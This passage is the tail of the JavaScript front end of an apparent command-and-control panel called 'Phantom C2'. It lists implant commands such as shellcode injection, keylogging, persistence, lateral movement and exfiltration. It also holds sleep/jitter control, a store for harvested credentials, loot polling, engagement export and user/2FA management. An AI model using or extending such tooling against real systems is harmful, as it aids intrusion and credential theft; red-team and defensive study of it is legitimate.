  if (_paletteFiltered.length === 0) {
    el.innerHTML = '<div style="padding:20px;text-align:center;color:var(--text-muted);font-size:13px">No commands found</div>';
    return;
  }
  // Group by category
  const cats = {};
  _paletteFiltered.forEach((c,i) => {
    (cats[c.cat] = cats[c.cat] || []).push({...c, _i: i});
  });
  let html = '';
  let idx = 0;
  Object.keys(cats).forEach(cat => {
    html += '<div class="palette-sep">' + cat + '</div>';
    cats[cat].forEach(c => {
      html += '<div class="palette-item' + (c._i === _paletteIdx ? ' active' : '') + '" onclick="runPaletteCmd(' + c._i + ')">' +
        '<span class="pi-icon">' + c.icon + '</span>' +
        '<span class="pi-cmd">' + c.cmd + '</span>' +
        '<span class="pi-desc">' + c.desc + '</span>' +
        '<span class="pi-cat">' + (c.agent ? '🖥 agent' : '🌐 global') + '</span>' +
        '</div>';
    });
  });
  el.innerHTML = html;
}

function paletteKeydown(e) {
  if (e.key === 'ArrowDown') {
    e.preventDefault();
    _paletteIdx = Math.min(_paletteIdx + 1, _paletteFiltered.length - 1);
    renderPalette();
    document.querySelector('.palette-item.active')?.scrollIntoView({block:'nearest'});
  } else if (e.key === 'ArrowUp') {
    e.preventDefault();
    _paletteIdx = Math.max(_paletteIdx - 1, 0);
    renderPalette();
    document.querySelector('.palette-item.active')?.scrollIntoView({block:'nearest'});
  } else if (e.key === 'Enter') {
    if (_paletteFiltered[_paletteIdx]) runPaletteCmd(_paletteIdx);
  } else if (e.key === 'Escape') {
    closePalette();
  }
}

function runPaletteCmd(idx) {
  const c = _paletteFiltered[idx];
  if (!c) return;
  closePalette();
  nav('terminal');
  const input = document.getElementById('term-input');
  if (input) {
    input.value = c.cmd;
    input.focus();
    // Auto-send if it's not a partial command needing args
    const needsArgs = ['shell','download','upload','portfwd','inject','shellcode','keylog','sleep','persist','lateral','token','pivot','socks','exfil','ad-adcs-request'].some(p => c.cmd === p);
    if (!needsArgs) sendTermCmd();
  }
}

// ──── Sleep/Jitter Control ────
async function updateSleep() {
  const agent = document.getElementById('agent-select').value;
  if (!agent) { alert('Select an agent first'); return; }
  const sleep = parseInt(document.getElementById('agent-sleep').value);
  const jitter = parseInt(document.getElementById('agent-jitter').value);
  if (!sleep || sleep < 1) { alert('Invalid sleep value'); return; }
  try {
    const resp = await fetch('/api/cmd', {
      method:'POST', headers:{'Content-Type':'application/json'},
      body: JSON.stringify({agent:agent, command:'sleep', args: sleep + ' ' + (jitter||0)})
    });
    const data = await resp.json();
    if (data.error) { alert(data.error); return; }
    termLog('system', 'Sleep updated to ' + sleep + 's / ' + (jitter||0) + '% jitter');
  } catch(e) { alert(e.message); }
}

// ──── Credential Manager (client-side store) ────
let credentials = JSON.parse(localStorage.getItem('phantom-creds') || '[]');

function showAddCred() {
  const form = document.getElementById('add-cred-form');
  form.style.display = form.style.display === 'none' ? 'block' : 'none';
}

function addCred() {
  const source = document.getElementById('cred-source').value.trim();
  const user = document.getElementById('cred-user').value.trim();
  const pass = document.getElementById('cred-pass').value.trim();
  const type = document.getElementById('cred-type').value;
  if (!user || !pass) { alert('Username and password required'); return; }
  credentials.push({source:source, username:user, password:pass, type:type, added:new Date().toLocaleString()});
  localStorage.setItem('phantom-creds', JSON.stringify(credentials));
  document.getElementById('cred-source').value = '';
  document.getElementById('cred-user').value = '';
  document.getElementById('cred-pass').value = '';
  renderCreds();
}

function removeCred(idx) {
  credentials.splice(idx, 1);
  localStorage.setItem('phantom-creds', JSON.stringify(credentials));
  renderCreds();
}

function renderCreds() {
  const table = document.getElementById('cred-table');
  if (!table) return;
  if (credentials.length === 0) {
    table.innerHTML = '<tr><td colspan="6" style="text-align:center;color:var(--text-muted);padding:24px">No credentials stored. Add them manually or they\'ll appear as you harvest them.</td></tr>';
    return;
  }
  table.innerHTML = credentials.map((c,i) => {
    const typeColors = {password:'var(--green)',hash:'var(--yellow)',token:'var(--blue)',key:'var(--cyan)',cookie:'var(--accent-light)'};
    return '<tr><td>'+c.source+'</td><td style="font-weight:600">'+c.username+'</td>' +
      '<td style="font-family:monospace;font-size:12px">'+c.password+'</td>' +
      '<td><span style="color:'+(typeColors[c.type]||'var(--text-muted)')+';font-size:11px;font-weight:600;text-transform:uppercase">'+c.type+'</span></td>' +
      '<td style="color:var(--text-muted);font-size:11px">'+c.added+'</td>' +
      '<td><button class="qbtn" onclick="removeCred('+i+')" style="color:var(--red);font-size:10px;padding:3px 8px">✕</button></td></tr>';
  }).join('');
}

// ──── Export Engagement Data ────
async function exportData() {
  try {
    const agents = await fetchJ('/api/agents');
    const tasks = await fetchJ('/api/tasks');
    const events = await fetchJ('/api/events') || [];
    const data = {
      exported_at: new Date().toISOString(),
      framework: 'Phantom C2',
      agents: agents,
      tasks: tasks,
      events: events,
      credentials: credentials
    };
    const blob = new Blob([JSON.stringify(data, null, 2)], {type:'application/json'});
    const url = URL.createObjectURL(blob);
    const a = document.createElement('a');
    a.href = url; a.download = 'phantom-export-' + new Date().toISOString().slice(0,10) + '.json';
    a.click(); URL.revokeObjectURL(url);
  } catch(e) { alert('Export failed: ' + e.message); }
}

// ──── Background FX (Matrix rain) ────
const fxState = {
  mode: localStorage.getItem('phantom-fx') || 'matrix',
  raf: 0, last: 0, cols: 0, drops: [], fs: 14,
  glyphs: 'アイウエオカキクケコサシスセソタチツテトナニヌネノ0123456789ABCDEF<>{}[]/\\$#%&*+='
};
const fxReduced = window.matchMedia && window.matchMedia('(prefers-reduced-motion: reduce)').matches;
function fxIsLight() { return document.documentElement.getAttribute('data-theme') === 'light'; }
function fxActive() { return fxState.mode === 'matrix' && !fxIsLight() && !fxReduced; }
function fxCssVar(name, fallback) {
  const v = getComputedStyle(document.documentElement).getPropertyValue(name).trim();
  return v || fallback;
}
function fxResize() {
  const c = document.getElementById('fx-matrix');
  if (!c) return;
  const dpr = Math.min(window.devicePixelRatio || 1, 2);
  c.width = Math.floor(window.innerWidth * dpr);
  c.height = Math.floor(window.innerHeight * dpr);
  c.style.width = window.innerWidth + 'px';
  c.style.height = window.innerHeight + 'px';
  const ctx = c.getContext('2d');
  ctx.setTransform(dpr, 0, 0, dpr, 0, 0);
  fxState.fs = window.innerWidth < 700 ? 12 : 14;
  fxState.cols = Math.ceil(window.innerWidth / fxState.fs);
  fxState.drops = Array.from({ length: fxState.cols }, () => Math.random() * -80);
}
function fxDraw(ts) {
  fxState.raf = 0;
  const c = document.getElementById('fx-matrix');
  if (!c || !fxActive()) return;
  const ctx = c.getContext('2d');
  if (ts - fxState.last >= 55) {
    fxState.last = ts;
    const w = window.innerWidth, h = window.innerHeight, fs = fxState.fs;
    ctx.fillStyle = fxCssVar('--matrix-fade', 'rgba(2,8,5,0.14)');
    ctx.fillRect(0, 0, w, h);
    ctx.font = fs + 'px "JetBrains Mono", Consolas, ui-monospace, monospace';
    const base = fxCssVar('--matrix-color', '#00ff88');
    const dim = fxCssVar('--matrix-dim', 'rgba(0,255,136,0.55)');
    for (let i = 0; i < fxState.cols; i++) {
      const y = fxState.drops[i] * fs;
      if (y > 0) {
        const ch = fxState.glyphs[(Math.random() * fxState.glyphs.length) | 0];
        ctx.fillStyle = Math.random() > 0.975 ? '#f2fff8' : (Math.random() > 0.45 ? base : dim);
        ctx.fillText(ch, i * fs, y);
      }
      fxState.drops[i]++;
      if (y > h && Math.random() > 0.975) fxState.drops[i] = Math.random() * -30;
    }
  }
  fxState.raf = requestAnimationFrame(fxDraw);
}
function fxStop() {
  if (fxState.raf) cancelAnimationFrame(fxState.raf);
  fxState.raf = 0;
  const c = document.getElementById('fx-matrix');
  if (c) c.getContext('2d').clearRect(0, 0, c.width, c.height);
}
function fxStart() {
  fxStop();
  renderFxButtons();
  if (!fxActive()) return;
  fxResize();
  fxState.last = 0;
  fxState.raf = requestAnimationFrame(fxDraw);
}
function fxRefresh() { fxStart(); }
function setFx(mode) {
  fxState.mode = mode;
  localStorage.setItem('phantom-fx', mode);
  const btn = document.getElementById('fx-btn');
  if (btn && btn.firstChild) btn.firstChild.textContent = mode === 'off' ? '🌑' : '🌌';
  fxStart();
}
function cycleFx() { setFx(fxState.mode === 'matrix' ? 'off' : 'matrix'); }
function renderFxButtons() {
  const el = document.getElementById('fx-modes');
  if (!el) return;
  const modes = [['matrix', 'Matrix Rain'], ['off', 'Static Grid Only']];
  el.innerHTML = modes.map(([id, label]) =>
    '<button class="fx-mode-btn' + (fxState.mode === id ? ' active' : '') + '" onclick="setFx(\'' + id + '\')">' + label + '</button>'
  ).join('');
}
window.addEventListener('resize', function() { if (fxState.raf) fxResize(); });
document.addEventListener('visibilitychange', function() { if (document.hidden) fxStop(); else fxStart(); });
setFx(fxState.mode);

// ──── Theme Toggle ────
const presetOrder = ['matrix','phantom','neon','abyss','blood','toxic','gold','amber','sunset','light'];
let currentPresetIdx = 0;

function toggleTheme() {
  currentPresetIdx = (currentPresetIdx + 1) % presetOrder.length;
  applyThemePreset(presetOrder[currentPresetIdx]);
}
// Load saved theme
(function() {
  const raw = localStorage.getItem('phantom-theme-preset') || 'matrix';
  const saved = themeAliases[raw] || raw;
  const idx = presetOrder.indexOf(saved);
  if (idx >= 0) currentPresetIdx = idx;
  applyThemePreset(saved);
})();

// ──── Remove Agent ────
async function removeAgent(agentId) {
  if (!confirm('Remove this dead agent?')) return;
  try {
    const TOKEN = document.cookie.split('phantom_session=')[1]?.split(';')[0] || '';
    const resp = await fetch('/api/agent/remove', {
      method: 'POST',
      headers: {'Content-Type': 'application/json', 'Cookie': 'phantom_session=' + TOKEN},
      body: JSON.stringify({id: agentId})
    });
    const data = await resp.json();
    if (data.error) { alert('Error: ' + data.error); return; }
    refreshAll();
  } catch(e) { alert('Error: ' + e.message); }
}

// ──── Users & Account ────
async function fetchMe() {
  try {
    const r = await fetch('/api/auth/me');
    window._me = r.ok ? await r.json() : null;
  } catch(e) { window._me = null; }
  const btn = document.getElementById('nav-users');
  if (btn) btn.style.display = '';
  loadAPIKeys();
}

function roleBadge(role) {
  const colors = { admin:'#8b5cf6', operator:'#22d3ee', viewer:'#64748b' };
  const c = colors[role] || '#64748b';
  return '<span style="color:'+c+';text-transform:capitalize">'+escHtml(role)+'</span>';
}

async function loadUsers() {
  const st = document.getElementById('users-status');
  let data = [];
  try { data = await fetchJ('/api/users'); } catch(e) {}
  if (data && data.error) { st.textContent = data.error; st.style.color = '#f43f5e'; return; }
  const me = (window._me && window._me.username) || '';
  const tbody = document.getElementById('users-table');
  tbody.innerHTML = (data || []).map(function(u) {
    const self = u.username === me;
    return '<tr>' +
      '<td>' + escHtml(u.username) + (self ? ' <span style="color:var(--text-muted);font-size:10px">(you)</span>' : '') + '</td>' +
      '<td>' + roleBadge(u.role) + '</td>' +
      '<td>' + escHtml(u.email || '—') + '</td>' +
      '<td>' + escHtml(u.created_at || '') + '</td>' +
      '<td>' + escHtml(u.last_login || '—') + '</td>' +
      '<td>' +
        '<button class="qbtn" style="font-size:11px;margin-right:6px" onclick="promptResetPassword(\'' + escAttr(u.username) + '\')">Reset PW</button>' +
        '<button class="qbtn" style="font-size:11px;margin-right:6px" onclick="promptSetEmail(\'' + escAttr(u.username) + '\')">Email</button>' +
        (self ? '' : '<button class="qbtn" style="font-size:11px;color:#f43f5e" onclick="deleteUser(\'' + escAttr(u.username) + '\')">Delete</button>') +
      '</td>' +
    '</tr>';
  }).join('');
}

function setUsersStatus(msg, isErr) {
  const el = document.getElementById('users-status');
  el.textContent = msg;
  el.style.color = isErr ? '#f43f5e' : '#34d399';
}

async function createUser() {
  const username = document.getElementById('nu-username').value.trim();
  const email = document.getElementById('nu-email').value.trim();
  const password = document.getElementById('nu-password').value;
  const role = 'operator';
  if (!username || !email || !password) { setUsersStatus('Username, email and password are required', true); return; }
  const resp = await fetch('/api/users', {method:'POST', headers:{'Content-Type':'application/json'}, body:JSON.stringify({username, email, password, role})});
  const data = await resp.json();
  setUsersStatus(data.error || 'Account created', !!data.error);
  if (!data.error) {
    document.getElementById('nu-username').value = '';
    document.getElementById('nu-email').value = '';
    document.getElementById('nu-password').value = '';
    loadUsers();
  }
}

async function deleteUser(username) {
  if (!confirm('Delete account "' + username + '"?')) return;
  const resp = await fetch('/api/users/delete', {method:'POST', headers:{'Content-Type':'application/json'}, body:JSON.stringify({username})});
  const data = await resp.json();
  setUsersStatus(data.error || 'Account deleted', !!data.error);
  if (!data.error) loadUsers();
}

async function promptResetPassword(username) {
  const password = prompt('New password for ' + username + ' (min 6 chars):');
  if (!password) return;
  const resp = await fetch('/api/users/reset', {method:'POST', headers:{'Content-Type':'application/json'}, body:JSON.stringify({username, password})});
  const data = await resp.json();
  setUsersStatus(data.error || 'Password reset for ' + username, !!data.error);
}

async function promptSetEmail(username) {
  const email = prompt('Email address for ' + username + ':');
  if (!email) return;
  const resp = await fetch('/api/users/email', {method:'POST', headers:{'Content-Type':'application/json'}, body:JSON.stringify({username, email})});
  const data = await resp.json();
  setUsersStatus(data.error || 'Email updated for ' + username, !!data.error);
  if (!data.error) loadUsers();
}

async function changeMyPassword() {
  const current_password = document.getElementById('pw-current').value;
  const new_password = document.getElementById('pw-new').value;
  const st = document.getElementById('pw-status');
  if (!current_password || !new_password) { st.textContent = 'Both fields are required'; st.style.color = '#f43f5e'; return; }
  const resp = await fetch('/api/auth/password', {method:'POST', headers:{'Content-Type':'application/json'}, body:JSON.stringify({current_password, new_password})});
  const data = await resp.json();
  st.textContent = data.error || 'Password updated';
  st.style.color = data.error ? '#f43f5e' : '#34d399';
  if (!data.error) { document.getElementById('pw-current').value = ''; document.getElementById('pw-new').value = ''; }
}

// ──── Two-Factor Authentication ────
async function load2FA() {
  const st = document.getElementById('tfa-status');
  if (!st) return;
  try {
    const r = await fetch('/api/auth/2fa/status');
    const d = await r.json();
    const on = !!d.enabled;
    st.textContent = on ? '2FA is enabled for your account.' : '2FA is not enabled.';
    document.getElementById('tfa-setup').style.display = 'none';
    document.getElementById('tfa-active').style.display = on ? 'block' : 'none';
    document.getElementById('tfa-start-btn').style.display = on ? 'none' : '';
  } catch(e) {}
}

function tfaMsg(msg, isErr) {
  const el = document.getElementById('tfa-msg');
  if (!el) return;
  el.textContent = msg;
  el.style.color = isErr ? '#f43f5e' : '#34d399';
}

async function start2FA() {
  const resp = await fetch('/api/auth/2fa/setup', {method:'POST'});
  const data = await resp.json();
  if (data.error) { tfaMsg(data.error, true); return; }
  document.getElementById('tfa-secret').textContent = data.secret;
  document.getElementById('tfa-setup').style.display = 'block';
  document.getElementById('tfa-code').value = '';
  tfaMsg('Secret generated. Enter a code to enable.', false);
}

async function enable2FA() {
  const code = document.getElementById('tfa-code').value.trim();
  const resp = await fetch('/api/auth/2fa/enable', {method:'POST', headers:{'Content-Type':'application/json'}, body:JSON.stringify({code})});
  const data = await resp.json();
  if (data.error) { tfaMsg(data.error, true); return; }
  tfaMsg('2FA enabled.', false);
  load2FA();
}

async function disable2FA() {
  const password = document.getElementById('tfa-disable-pw').value;
  const resp = await fetch('/api/auth/2fa/disable', {method:'POST', headers:{'Content-Type':'application/json'}, body:JSON.stringify({password})});
  const data = await resp.json();
  if (data.error) { tfaMsg(data.error, true); return; }
  tfaMsg('2FA disabled.', false);
  document.getElementById('tfa-disable-pw').value = '';
  load2FA();
}

// ──── Init ────
fetchMe();
loadTaskQueue();
loadPayloadHistory();
setInterval(loadTaskQueue, 8000);
// Load engagement notes
const notesEl = document.getElementById('engagement-notes-text');
if (notesEl) notesEl.value = engagementNotes;
renderCreds();
renderMitre();
loadTemplates();
loadAutoTasks();
loadAuditLog();
loadLoot();
document.getElementById('agent-select').onchange = onAgentSelect;
refreshAll();
setInterval(refreshAll, 4000);
setInterval(loadAuditLog, 10000);
setInterval(loadLoot, 15000);
setInterval(function(){ drawPivotGraph(); updateIOC(); }, 5000);
setTimeout(function(){ drawPivotGraph(); updateIOC(); }, 2000);
</script>
<!-- Copy toast -->
<div class="copy-toast" id="copy-toast">✓ Copied</div>

<!-- Command Palette -->
<div id="cmd-palette-overlay" onclick="if(event.target===this)closePalette()">
  <div id="cmd-palette">
    <input id="cmd-palette-input" placeholder="Search commands..." oninput="filterPalette(this.value)" onkeydown="paletteKeydown(event)" autocomplete="off" spellcheck="false">
    <div id="cmd-palette-results"></div>
  </div>
</div>

</body>
</html>`
